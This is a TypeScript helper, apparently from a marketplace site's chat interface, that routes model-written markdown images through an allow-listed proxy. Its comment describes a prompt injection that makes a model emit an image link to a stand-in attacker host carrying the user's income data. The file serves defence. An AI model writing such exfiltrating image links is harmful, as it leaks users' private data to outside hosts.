import { imageUrl } from '../../api/client'

const PROXY_PATH = '/api/v1/img?'

/**
 * Where the browser may fetch an image the model wrote in markdown, or null.
 *
 * The model's text can carry an injection read in a listing or a PDF:
 * `![](https://attacker.tld/p?d=<income>)` would make the browser send the
 * user's data to that host, with no click (THREAT_MODEL T26). So the browser
 * never fetches a host the model chose: every https image goes through the
 * site's photo proxy, which serves only the allow-listed marketplace CDNs.
 * Anything else (http, data:, a relative URL into the API) is not fetched.
 */
export function chatImageSrc(src: string | undefined): string | null {
  if (!src) return null
  if (src.startsWith(PROXY_PATH)) return src
  let url: URL
  try {
    url = new URL(src)
  } catch {
    return null
  }
  return url.protocol === 'https:' ? imageUrl(url.href) : null
}
